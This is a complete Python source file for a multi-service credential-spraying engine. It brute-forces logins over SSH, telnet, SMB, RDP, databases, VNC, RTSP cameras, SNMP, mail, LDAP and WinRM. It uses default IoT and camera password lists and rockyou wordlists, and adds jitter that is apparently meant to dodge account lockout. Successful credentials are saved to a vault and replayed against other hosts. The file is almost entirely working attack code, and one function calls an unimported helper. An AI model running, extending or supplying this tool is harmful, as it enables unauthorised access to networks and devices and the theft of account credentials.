"""
cred_spray.py — Multi-service credential spraying engine (ENHANCED).

Takes cred pairs from cred_vault (or explicit lists) and tests them
against target hosts on multiple services in parallel.

Supported services:
  telnet, ssh, ftp, http-basic, wordpress (xmlrpc),
  smb, rdp, mysql, mssql, postgres, redis, mongo, vnc,
  rtsp, snmp, smtp, pop3, imap, ldap, winrm

Public API:
    spray(targets, service, users=None, passwords=None, ...) -> list[dict]
    spray_from_vault(targets, service=None, ...) -> list[dict]
    spray_multi(targets, services=None, ...) -> dict[service -> list[dict]]
"""
from __future__ import annotations

import base64
import hashlib
import imaplib
import re
import os as _os
import poplib
import random
import smtplib
import socket
import struct
import subprocess
import threading
import time
import itertools
from concurrent.futures import ThreadPoolExecutor, FIRST_COMPLETED, wait as _fut_wait
from datetime import datetime

_HAS_NTLM = False
try:
    from requests_ntlm import HttpNtlmAuth as _NtlmAuth
    _HAS_NTLM = True
except ImportError:
    pass

from database import add_credential, get_unique_cred_pairs, log_scan

try:
    import paramiko
    HAS_PARAMIKO = True
except Exception:
    HAS_PARAMIKO = False

try:
    import requests as _req
    HAS_REQUESTS = True
except Exception:
    HAS_REQUESTS = False

try:
    import pymysql
    HAS_PYMYSQL = True
except Exception:
    HAS_PYMYSQL = False

try:
    import psycopg2
    HAS_PSYCOPG2 = True
except Exception:
    HAS_PSYCOPG2 = False

try:
    import pymssql
    HAS_PYMSSQL = True
except Exception:
    HAS_PYMSSQL = False

try:
    import ldap3
    HAS_LDAP3 = True
except Exception:
    HAS_LDAP3 = False

try:
    from Crypto.Cipher import DES
    HAS_CRYPTO = True
except Exception:
    HAS_CRYPTO = False

try:
    from impacket.smbconnection import SMBConnection
    HAS_IMPACKET_SMB = True
except Exception:
    HAS_IMPACKET_SMB = False

try:
    from impacket.tds import MSSQL
    HAS_IMPACKET_TDS = True
except Exception:
    HAS_IMPACKET_TDS = False


# =====================================================================
#  Default credential lists — extended, IoT + camera heavy
# =====================================================================
DEFAULT_USERS = [
    'root', 'admin', 'administrator', 'user', 'test', 'guest', 'operator',
    'ubnt', 'pi', 'default', 'support', 'service', 'manager', 'supervisor',
    'tech', 'technician', 'demo', 'anonymous', 'ftpuser', 'www', 'webadmin',
    'netadmin', 'sysadmin', 'oracle', 'postgres', 'mysql', 'sa', 'ftp',
    'mail', 'nobody', 'vagrant', 'deploy', 'ubuntu', 'centos', 'nagios',
    'zabbix', 'monitor', 'viewer', 'camera', 'dvr', 'nvr',
]

DEFAULT_PASSWORDS = [
    '', 'admin', 'password', 'password1', '123456', '12345678', 'root', 'toor',
    'admin123', 'pass', '1234', '12345', 'default', 'guest', 'changeme',
    'letmein', 'test', 'qwerty', 'abc123', '111111', '000000', 'master',
    'welcome', 'login', 'pass123', 'p@ssw0rd', 'P@ssw0rd', 'P@$$w0rd',
    'Admin123', 'admin@123', '123456789', 'iloveyou', 'sunshine', 'monkey',
    'dragon', 'trustno1', 'hello', 'shadow', 'letmein!', 'passw0rd',
    '1q2w3e4r', 'zxcvbnm', 'qwerty123', '1qaz2wsx', '1234567890',
    'admin1234', 'ubnt', 'support', 'service', '123qwe', 'Admin@123',
    '888888', '666666', '123abc', 'system', 'hikvision', 'dahua', 'axis',
    '1111', '2222', '3333', 'supervisor', 'manager', 'operator',
]

SNMP_COMMUNITIES = [
    'public', 'private', 'community', 'manager', 'snmpd', 'admin', 'cisco',
    'router', 'internal', 'secret', 'monitor', 'read', 'write', 'all',
    'network', 'setup', 'test', 'default', 'guest', 'snmp', 'SNMP',
    'comcast', 'cable', 'switch', 'device', 'home', 'wireless',
]

# =====================================================================
#  Rockyou integration — lazy loaded, cached, deduped
# =====================================================================
_ROCKYOU_PATH = _os.path.join(_os.path.dirname(_os.path.abspath(__file__)), 'rockyou.txt')
_USERS_PATH   = _os.path.join(_os.path.dirname(_os.path.abspath(__file__)), 'users.txt')
_rockyou_cache: list | None = None
_users_cache:   list | None = None


def _load_wordlist(path: str) -> list:
    """Generic line-by-line wordlist loader (UTF-8, ignores bad bytes)."""
    words = []
    with open(path, 'rb') as f:
        for line in f:
            w = line.rstrip(b'\r\n').decode('utf-8', errors='ignore')
            if w:
                words.append(w)
    return words


def load_rockyou(limit: int = 0, prepend_defaults: bool = True) -> list:
    """
    Load rockyou.txt as password list. Cached after first call.
    limit=0 → full ~14M list.
    prepend_defaults=True keeps DEFAULT_PASSWORDS at the front.
    """
    global _rockyou_cache
    if _rockyou_cache is None:
        if not _os.path.isfile(_ROCKYOU_PATH):
            return DEFAULT_PASSWORDS
        try:
            _rockyou_cache = _load_wordlist(_ROCKYOU_PATH)
        except Exception:
            return DEFAULT_PASSWORDS

    pwds = _rockyou_cache if not limit else _rockyou_cache[:limit]
    if prepend_defaults:
        seen = set(DEFAULT_PASSWORDS)
        return DEFAULT_PASSWORDS + [p for p in pwds if p not in seen]
    return pwds


def load_users(limit: int = 0, prepend_defaults: bool = True) -> list:
    """
    Load users.txt as username list. Cached after first call.
    Falls back to DEFAULT_USERS if file not found.
    Drop any users.txt in the project folder to override the built-in list.
    limit=0 → full file.
    """
    global _users_cache
    if _users_cache is None:
        if not _os.path.isfile(_USERS_PATH):
            return DEFAULT_USERS
        try:
            _users_cache = _load_wordlist(_USERS_PATH)
        except Exception:
            return DEFAULT_USERS

    us = _users_cache if not limit else _users_cache[:limit]
    if prepend_defaults:
        seen = set(DEFAULT_USERS)
        return DEFAULT_USERS + [u for u in us if u not in seen]
    return us


def rockyou_available() -> bool:
    return _os.path.isfile(_ROCKYOU_PATH)


def users_list_available() -> bool:
    return _os.path.isfile(_USERS_PATH)


# =====================================================================
#  Lockout detection + jitter
# =====================================================================
_lockout: dict[tuple, int] = {}
_lockout_lock = threading.Lock()
LOCKOUT_THRESHOLD = 6


def _track(ip: str, user: str, svc: str, hit: bool) -> int:
    key = (ip, user, svc)          # include service — fixes cross-service bleed
    with _lockout_lock:
        if hit:
            _lockout[key] = 0
        else:
            _lockout[key] = _lockout.get(key, 0) + 1
        return _lockout.get(key, 0)


def _jitter(ip: str, user: str, svc: str):
    count = _lockout.get((ip, user, svc), 0)
    if count > LOCKOUT_THRESHOLD:
        time.sleep(random.uniform(1.5, 3.5))
    elif count > 3:
        time.sleep(random.uniform(0.1, 0.6))


# =====================================================================
#  Smart pair ordering — high-probability combos first
# =====================================================================
def _smart_pairs_iter(users: list, passwords):
    """Lazy generator: priority combos first, then full password sweep.
    Never builds a list — O(1) memory beyond the passwords iterable itself."""
    priority: set = set()
    for u in users:
        for p in (u, '', u.lower(), u + '123', u + '1', u + '!',
                  u + '1234', u + '@123', 'admin', 'password', '123456', 'root'):
            k = (u, p)
            if k not in priority:
                priority.add(k)
                yield k
    for u in users:
        for p in passwords:
            k = (u, p)
            if k not in priority:
                yield k


# =====================================================================
#  Per-service check functions — return (user, pwd) or None
# =====================================================================

def _check_telnet(ip, port, user, pwd, timeout=6):
    try:
        import telnetlib
        tn = telnetlib.Telnet(ip, port, timeout=timeout)
        idx, m, _ = tn.expect([b'login:', b'Login:', b'Username:', b'user:',
                                b'# ', b'$ '], timeout=timeout)
        if m and m.group(0) in [b'login:', b'Login:', b'Username:', b'user:']:
            tn.write(user.encode() + b'\r\n')
            time.sleep(0.4)
            _, m2, _ = tn.expect([b'Password:', b'password:', b'# ', b'$ '], timeout=4)
            if m2 and m2.group(0) in [b'Password:', b'password:']:
                tn.write(pwd.encode() + b'\r\n')
                time.sleep(0.7)
                _, m3, _ = tn.expect(
                    [b'# ', b'$ ', b'> ', b'Login incorrect', b'denied',
                     b'failed', b'invalid'], timeout=5)
                if m3 and m3.group(0) not in [b'Login incorrect', b'denied',
                                               b'failed', b'invalid']:
                    tn.close()
                    return (user, pwd)
        elif m and m.group(0) in [b'# ', b'$ ']:
            tn.close()
            return (user, pwd)
        tn.close()
    except Exception:
        pass
    return None


def _check_ssh(ip, port, user, pwd, timeout=6):
    if not HAS_PARAMIKO:
        return None
    try:
        cli = paramiko.SSHClient()
        cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        cli.connect(ip, port=port, username=user, password=pwd,
                    timeout=timeout, allow_agent=False, look_for_keys=False,
                    banner_timeout=timeout)
        cli.close()
        return (user, pwd)
    except paramiko.AuthenticationException:
        return None
    except Exception:
        return None


def _check_ftp(ip, port, user, pwd, timeout=6):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.recv(1024)
        s.sendall(f'USER {user}\r\n'.encode())
        s.recv(512)
        s.sendall(f'PASS {pwd}\r\n'.encode())
        resp = s.recv(512).decode(errors='replace')
        s.sendall(b'QUIT\r\n')
        s.close()
        if resp.startswith('230'):
            return (user, pwd)
    except Exception:
        pass
    return None


def _check_http_basic(ip, port, user, pwd, timeout=6):
    if not HAS_REQUESTS:
        return None
    proto = 'https' if port in (443, 8443) else 'http'
    url = f'{proto}://{ip}:{port}/'
    try:
        # First probe without auth to get baseline status
        base = _req.get(url, timeout=timeout, verify=False, allow_redirects=True)
        base_code = base.status_code
        r = _req.get(url, auth=(user, pwd), timeout=timeout, verify=False,
                     allow_redirects=True)
        # Accept ONLY 2xx AND must be different from unauthenticated baseline
        if 200 <= r.status_code < 300 and r.status_code != base_code:
            return (user, pwd)
        # Also accept: was 401/403 without creds, now 2xx with creds
        if base_code in (401, 403, 407) and 200 <= r.status_code < 300:
            return (user, pwd)
    except Exception:
        pass
    return None


def _check_wordpress(ip, port, user, pwd, timeout=8):
    if not HAS_REQUESTS:
        return None
    proto = 'https' if port in (443, 8443) else 'http'
    url = f'{proto}://{ip}:{port}/xmlrpc.php'
    body = (f'<?xml version="1.0"?>'
            f'<methodCall><methodName>wp.getUsersBlogs</methodName>'
            f'<params><param><value>{user}</value></param>'
            f'<param><value>{pwd}</value></param></params></methodCall>')
    try:
        r = _req.post(url, data=body, timeout=timeout, verify=False,
                      headers={'Content-Type': 'text/xml'})
        if 'isAdmin' in r.text or 'blogName' in r.text:
            return (user, pwd)
    except Exception:
        pass
    return None


def _check_redis(ip, port, user, pwd, timeout=4):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        if user and user not in ('default', 'redis'):
            s.sendall(f'AUTH {user} {pwd}\r\n'.encode())
        elif pwd:
            s.sendall(f'AUTH {pwd}\r\n'.encode())
            resp = s.recv(256).decode(errors='replace')
            if '+OK' not in resp:
                s.close()
                return None
        s.sendall(b'PING\r\n')
        resp = s.recv(128).decode(errors='replace')
        s.close()
        if '+PONG' in resp:
            return (user or 'default', pwd)
    except Exception:
        pass
    return None


def _check_mysql(ip, port, user, pwd, timeout=5):
    if HAS_PYMYSQL:
        try:
            conn = pymysql.connect(host=ip, port=port, user=user,
                                   password=pwd, connect_timeout=timeout,
                                   database='')
            conn.close()
            return (user, pwd)
        except pymysql.OperationalError:
            return None
        except Exception:
            return None
    try:
        r = subprocess.run(
            ['mysql', '-h', ip, '-P', str(port), '-u', user, f'-p{pwd}', '-e', 'SELECT 1'],
            capture_output=True, timeout=timeout)
        if r.returncode == 0:
            return (user, pwd)
    except Exception:
        pass
    return None


def _check_mssql(ip, port, user, pwd, timeout=5):
    if HAS_PYMSSQL:
        try:
            conn = pymssql.connect(server=ip, port=port, user=user,
                                   password=pwd, login_timeout=timeout,
                                   timeout=timeout)
            conn.close()
            return (user, pwd)
        except Exception:
            return None
    if HAS_IMPACKET_TDS:
        try:
            ms = MSSQL(ip, port)
            ms.connect()
            res = ms.login(None, user, pwd, None, None, False)
            ms.disconnect()
            return (user, pwd) if res else None
        except Exception:
            return None
    return None


def _check_postgres(ip, port, user, pwd, timeout=5):
    if not HAS_PSYCOPG2:
        return None
    try:
        conn = psycopg2.connect(host=ip, port=port, user=user, password=pwd,
                                dbname='postgres', connect_timeout=timeout)
        conn.close()
        return (user, pwd)
    except Exception:
        return None


def _check_mongo(ip, port, user, pwd, timeout=5):
    try:
        from pymongo import MongoClient
        from pymongo.errors import OperationFailure, ConnectionFailure
        client = MongoClient(ip, port, username=user, password=pwd,
                             serverSelectionTimeoutMS=timeout * 1000,
                             connectTimeoutMS=timeout * 1000,
                             authSource='admin')
        client.admin.command('ping')
        client.close()
        return (user, pwd)
    except Exception:
        pass
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        ismaster = (b'\x3f\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00'
                    b'\xd4\x07\x00\x00\x00\x00\x00\x00admin.$cmd\x00'
                    b'\x00\x00\x00\x00\x01\x00\x00\x00'
                    b'\x15\x00\x00\x00\x10isMaster\x00\x01\x00\x00\x00\x00')
        s.sendall(ismaster)
        resp = s.recv(4096)
        s.close()
        if resp and len(resp) > 20 and b'ismaster' in resp.lower():
            return ('anonymous', 'noauth')
    except Exception:
        pass
    return None


def _check_vnc(ip, port, user, pwd, timeout=5):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        banner = s.recv(256)
        if b'RFB' not in banner:
            s.close()
            return None
        s.sendall(banner[:12])
        num_types_raw = s.recv(1)
        if not num_types_raw:
            s.close()
            return None
        num_types = struct.unpack('B', num_types_raw)[0]
        if num_types == 0:
            s.close()
            return None
        sec_types = list(s.recv(num_types))
        if 2 in sec_types and HAS_CRYPTO:
            s.sendall(b'\x02')
            challenge = s.recv(16)
            if len(challenge) != 16:
                s.close()
                return None
            raw_key = (pwd or '')[:8].ljust(8, '\x00').encode('latin-1')
            key = bytes(int(f'{b:08b}'[::-1], 2) for b in raw_key)
            cipher = DES.new(key, DES.MODE_ECB)
            s.sendall(cipher.encrypt(challenge))
            result_data = s.recv(4)
            s.close()
            if len(result_data) == 4 and struct.unpack('>I', result_data)[0] == 0:
                return ('vnc', pwd or 'noauth')
        elif 1 in sec_types:
            s.sendall(b'\x01')
            s.close()
            return ('vnc', 'noauth')
        s.close()
    except Exception:
        pass
    return None


def _check_smb(ip, port, user, pwd, timeout=5):
    if not HAS_IMPACKET_SMB:
        return None
    try:
        smb = SMBConnection(ip, ip, sess_port=port, timeout=timeout)
        smb.login(user, pwd)
        smb.close()
        return (user, pwd)
    except Exception:
        pass
    return None


def _check_rdp(ip, port, user, pwd, timeout=5):
    """RDP: TPKT fingerprint + impacket NTLMv2 auth. No xfreerdp needed."""
    # Phase 1 — confirm RDP via X.224 TPKT negotiation
    try:
        neg_req = (b'\x03\x00\x00\x13'
                   b'\x0e\xe0\x00\x00\x00\x00\x00'
                   b'\x01\x00\x08\x00\x03\x00\x00\x00')
        with socket.create_connection((ip, port), timeout=timeout) as s:
            s.sendall(neg_req)
            resp = s.recv(64)
        if len(resp) < 6 or resp[0] != 0x03 or resp[5] != 0xd0:
            return None
    except Exception:
        return None

    # Phase 2 — NTLM auth via impacket SMBConnection (same Windows creds)
    # Falls back gracefully if impacket not installed or SMB not open
    if HAS_IMPACKET_SMB:
        try:
            smb = SMBConnection(ip, ip, sess_port=445, timeout=timeout)
            smb.login(user, pwd, domain='')
            smb.close()
            return (user, pwd)
        except Exception as e:
            err = str(e)
            if 'STATUS_LOGON_FAILURE' in err or 'STATUS_ACCOUNT_LOCKED' in err:
                return None
            if 'STATUS_ACCESS_DENIED' in err:
                # Creds valid but no admin share — still a win
                return (user, pwd)
            # SMB not open / other error: can't verify
            pass
    return None


def _rtsp_digest(ip, port, user, pwd, realm, nonce, timeout=5):
    """Compute RTSP Digest auth response and retry DESCRIBE."""
    uri = f'rtsp://{ip}:{port}/'
    ha1 = hashlib.md5(f'{user}:{realm}:{pwd}'.encode()).hexdigest()
    ha2 = hashlib.md5(f'DESCRIBE:{uri}'.encode()).hexdigest()
    resp_hash = hashlib.md5(f'{ha1}:{nonce}:{ha2}'.encode()).hexdigest()
    auth_hdr = (f'Authorization: Digest username="{user}", realm="{realm}", '
                f'nonce="{nonce}", uri="{uri}", response="{resp_hash}"\r\n')
    req = (f'DESCRIBE {uri} RTSP/1.0\r\nCSeq: 2\r\n'
           f'User-Agent: LibVLC/3.0.18\r\nAccept: application/sdp\r\n'
           f'{auth_hdr}\r\n')
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.sendall(req.encode())
        resp = s.recv(4096).decode(errors='replace')
        s.close()
        return 'RTSP/1.0 200' in resp
    except Exception:
        return False


def _check_rtsp(ip, port, user, pwd, timeout=5):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        # Try Basic auth first
        creds = base64.b64encode(f'{user}:{pwd}'.encode()).decode()
        req = (f'DESCRIBE rtsp://{ip}:{port}/ RTSP/1.0\r\n'
               f'CSeq: 1\r\nUser-Agent: LibVLC/3.0.18\r\n'
               f'Accept: application/sdp\r\n'
               f'Authorization: Basic {creds}\r\n\r\n')
        s.sendall(req.encode())
        resp = s.recv(4096).decode(errors='replace')
        s.close()
        if 'RTSP/1.0 200' in resp:
            return (user, pwd)
        # Server rejected Basic — try Digest
        if 'RTSP/1.0 401' in resp:
            realm_m = re.search(r'realm="([^"]+)"', resp, re.I)
            nonce_m = re.search(r'nonce="([^"]+)"', resp, re.I)
            if realm_m and nonce_m:
                if _rtsp_digest(ip, port, user, pwd,
                                realm_m.group(1), nonce_m.group(1), timeout):
                    return (user, pwd)
    except Exception:
        pass
    return None


def _check_snmp(ip, port, user, pwd, timeout=4):
    community = pwd or 'public'
    try:
        def _blen(n):
            if n < 0x80:
                return bytes([n])
            enc = n.to_bytes((n.bit_length() + 7) // 8, 'big')
            return bytes([0x80 | len(enc)]) + enc

        def _bint(n):
            enc = n.to_bytes(max(1, (n.bit_length() + 8) // 8), 'big')
            return b'\x02' + _blen(len(enc)) + enc

        def _bstr(s):
            b = s.encode() if isinstance(s, str) else s
            return b'\x04' + _blen(len(b)) + b

        oid_bytes = b'\x2b\x06\x01\x02\x01\x01\x01\x00'
        oid_tlv = b'\x06' + _blen(len(oid_bytes)) + oid_bytes
        varbind = b'\x30' + _blen(len(oid_tlv) + 2) + oid_tlv + b'\x05\x00'
        varbind_list = b'\x30' + _blen(len(varbind)) + varbind
        pdu_body = (_bint(random.randint(1, 0x7FFFFFFF)) +
                    _bint(0) + _bint(0) + varbind_list)
        pdu = b'\xa0' + _blen(len(pdu_body)) + pdu_body
        msg_body = _bint(1) + _bstr(community) + pdu
        msg = b'\x30' + _blen(len(msg_body)) + msg_body

        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(timeout)
        s.sendto(msg, (ip, port))
        resp, _ = s.recvfrom(65535)
        s.close()
        # Validate: must be SEQUENCE(0x30) + contain GetResponse PDU (0xa2)
        # + error-status must be 0 (no error)
        if resp and resp[0:1] == b'\x30' and b'\xa2' in resp:
            # Find GetResponse PDU and check error-status field
            pdu_idx = resp.find(b'\xa2')
            # error-status is encoded as INTEGER 0 after request-id
            # Quick check: error-status INTEGER 0 appears as \x02\x01\x00
            # within first 48 bytes past PDU start
            pdu_slice = resp[pdu_idx:pdu_idx + 48]
            if b'\x02\x01\x00' in pdu_slice:  # error-status = 0
                return ('snmp', community)
    except Exception:
        pass
    return None


def _check_smtp(ip, port, user, pwd, timeout=6):
    try:
        if port == 465:
            server = smtplib.SMTP_SSL(ip, port, timeout=timeout)
        else:
            server = smtplib.SMTP(ip, port, timeout=timeout)
            try:
                server.starttls()
            except Exception:
                pass
        server.login(user, pwd)
        server.quit()
        return (user, pwd)
    except smtplib.SMTPAuthenticationError:
        return None
    except Exception:
        return None


def _check_pop3(ip, port, user, pwd, timeout=6):
    try:
        if port == 995:
            m = poplib.POP3_SSL(ip, port, timeout=timeout)
        else:
            m = poplib.POP3(ip, port, timeout=timeout)
        m.user(user)
        m.pass_(pwd)
        m.quit()
        return (user, pwd)
    except poplib.error_proto:
        return None
    except Exception:
        return None


def _check_imap(ip, port, user, pwd, timeout=6):
    try:
        if port == 993:
            m = imaplib.IMAP4_SSL(ip, port)
        else:
            m = imaplib.IMAP4(ip, port)
        m.login(user, pwd)
        m.logout()
        return (user, pwd)
    except imaplib.IMAP4.error:
        return None
    except Exception:
        return None


def _check_ldap(ip, port, user, pwd, timeout=5):
    if not HAS_LDAP3:
        return None
    try:
        srv = ldap3.Server(ip, port=port, connect_timeout=timeout,
                           get_info=ldap3.NONE)
        conn = ldap3.Connection(srv, user=user, password=pwd,
                                authentication=ldap3.SIMPLE, auto_bind=False)
        if conn.bind():
            conn.unbind()
            return (user, pwd)
    except Exception:
        pass
    return None


def _check_winrm(ip, port, user, pwd, timeout=6):
    """WinRM — tries NTLM first (most common), falls back to Basic."""
    if not HAS_REQUESTS:
        return None
    url = f'http://{ip}:{port}/wsman'
    body = ('<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"'
            ' xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/'
            'wsmanidentity.xsd"><s:Body><wsmid:Identify/></s:Body></s:Envelope>')
    hdrs = {'Content-Type': 'application/soap+xml;charset=UTF-8'}
    # Try NTLM first (requests-ntlm)
    if _HAS_NTLM:
        try:
            r = _req.post(url, data=body, timeout=timeout,
                          auth=_NtlmAuth(user, pwd), headers=hdrs)
            if r.status_code == 200 and 'ProductVendor' in r.text:
                return (user, pwd)
            if r.status_code == 401:
                return None  # NTLM handshake failed = wrong creds
        except Exception:
            pass
    # Fallback: Basic auth (uncommon on WinRM but some configs allow it)
    try:
        r = _req.post(url, data=body, auth=(user, pwd), timeout=timeout,
                      headers=hdrs)
        if r.status_code == 200 and 'ProductVendor' in r.text:
            return (user, pwd)
    except Exception:
        pass
    return None


# =====================================================================
#  Service dispatcher
# =====================================================================
SERVICE_MAP = {
    'telnet':     (_check_telnet,    23),
    'ssh':        (_check_ssh,       22),
    'ftp':        (_check_ftp,       21),
    'http-basic': (_check_http_basic, 80),
    'wordpress':  (_check_wordpress, 80),
    'redis':      (_check_redis,     6379),
    'mysql':      (_check_mysql,     3306),
    'mssql':      (_check_mssql,     1433),
    'postgres':   (_check_postgres,  5432),
    'mongo':      (_check_mongo,     27017),
    'vnc':        (_check_vnc,       5900),
    'smb':        (_check_smb,       445),
    'rdp':        (_check_rdp,       3389),
    'rtsp':       (_check_rtsp,      554),
    'snmp':       (_check_snmp,      161),
    'smtp':       (_check_smtp,      25),
    'pop3':       (_check_pop3,      110),
    'imap':       (_check_imap,      143),
    'ldap':       (_check_ldap,      389),
    'winrm':      (_check_winrm,     5985),
}


# =====================================================================
#  Public API
# =====================================================================
def spray(targets, service='telnet', users=None, passwords=None,
          port=None, threads=20, timeout=6, stop_on_hit=True,
          callback=None, jitter=True, rockyou_limit: int = 50000):
    """
    Spray cred combos against targets for a single service.
    targets       : list of IP strings
    rockyou_limit : max passwords from rockyou (0 = full ~14M). Default 50k.
                    Ignored when passwords= is explicitly passed.
    Returns       : list of {'ip','port','user','pwd','service'}
    """
    fn, default_port = SERVICE_MAP.get(service, (None, 0))
    if not fn:
        return []
    port = port or default_port

    _users = users if users is not None else load_users()
    if passwords is not None:
        _pwds = passwords
    elif service == 'snmp':
        _pwds = SNMP_COMMUNITIES
    else:
        _pwds = load_rockyou(limit=rockyou_limit)

    hits: list = []
    done = 0
    lock = threading.Lock()
    stop_events = {ip: threading.Event() for ip in targets}

    def _try(ip, u, p):
        nonlocal done
        if stop_on_hit and stop_events[ip].is_set():
            return None
        if jitter:
            _jitter(ip, u, service)
        res = fn(ip, port, u, p, timeout=timeout)
        with lock:
            done += 1
        _track(ip, u, service, res is not None)
        if res:
            hit = {'ip': ip, 'port': port, 'user': res[0],
                   'pwd': res[1], 'service': service}
            with lock:
                hits.append(hit)
                if stop_on_hit:
                    stop_events[ip].set()
            add_credential(username=res[0], password=res[1],
                           service=service, source_ip=ip,
                           port=port, verified=1)
            log_scan('cred_spray', ip, service, f'{res[0]}:{res[1]}', 1)
            if callback:
                callback('hit', hit)
            return hit
        with lock:
            _done = done
        if callback and _done % 100 == 0:
            callback('progress', {'done': _done, 'hits': len(hits)})
        return None

    # ── True sliding-window submission ──────────────────────────────────
    # At most WINDOW futures live in memory at once.
    # Task generator is lazy: pairs are never built into a full list.
    WINDOW = threads * 4

    def _task_gen():
        """Flat lazy stream of (ip, u, p) — skips stopped IPs inline."""
        for ip in targets:
            for u, p in _smart_pairs_iter(_users, _pwds):
                if stop_on_hit and stop_events[ip].is_set():
                    break
                yield ip, u, p

    with ThreadPoolExecutor(max_workers=threads) as pool:
        task_it = _task_gen()
        pending: set = {
            pool.submit(_try, ip, u, p)
            for ip, u, p in itertools.islice(task_it, WINDOW)
        }
        while pending:
            finished, pending = _fut_wait(pending, return_when=FIRST_COMPLETED)
            for f in finished:
                f.result()
            # Refill the window slot-by-slot
            for _ in range(len(finished)):
                try:
                    ip, u, p = next(task_it)
                    pending.add(pool.submit(_try, ip, u, p))
                except StopIteration:
                    break

    if callback:
        callback('done', {'hits': len(hits), 'done': done})
    return hits


def spray_from_vault(targets, service=None, port=None, threads=20,
                     timeout=6, callback=None):
    """Replay cred_vault pairs against targets."""
    pairs = get_unique_cred_pairs(service=service, limit=2000)
    if not pairs:
        return []
    users = list(set(p[0] for p in pairs))
    passwords = list(set(p[1] for p in pairs))
    return spray(targets, service=service or 'telnet',
                 users=users, passwords=passwords,
                 port=port, threads=threads, timeout=timeout,
                 callback=callback, stop_on_hit=False)


def spray_multi(targets, services=None, users=None, passwords=None,
                threads=15, timeout=6, callback=None,
                parallel_services=True):
    """
    Spray across multiple services.
    parallel_services=True runs all services concurrently.
    Returns dict {service -> list[hit]}.
    """
    services = services or list(SERVICE_MAP.keys())
    out: dict = {svc: [] for svc in services}

    if parallel_services:
        with ThreadPoolExecutor(max_workers=len(services)) as pool:
            futs = {
                pool.submit(spray, targets, svc, users, passwords,
                            None, threads, timeout, True, callback): svc
                for svc in services
            }
            for f in as_completed(futs):
                svc = futs[f]
                try:
                    out[svc] = f.result()
                except Exception:
                    pass
    else:
        for svc in services:
            if callback:
                callback('service_start', {'service': svc})
            out[svc] = spray(targets, service=svc, users=users,
                             passwords=passwords, threads=threads,
                             timeout=timeout, callback=callback)
    return out


if __name__ == '__main__':
    import sys
    if len(sys.argv) < 3:
        print('usage: cred_spray.py <ip> <service> [user] [pass]')
        sys.exit(1)
    ip = sys.argv[1]
    svc = sys.argv[2]
    u = [sys.argv[3]] if len(sys.argv) > 3 else None
    p = [sys.argv[4]] if len(sys.argv) > 4 else None
    results = spray([ip], service=svc, users=u, passwords=p,
                    callback=lambda t, d: print(f'[{t}] {d}'))
    print(f'\nHits: {results}')
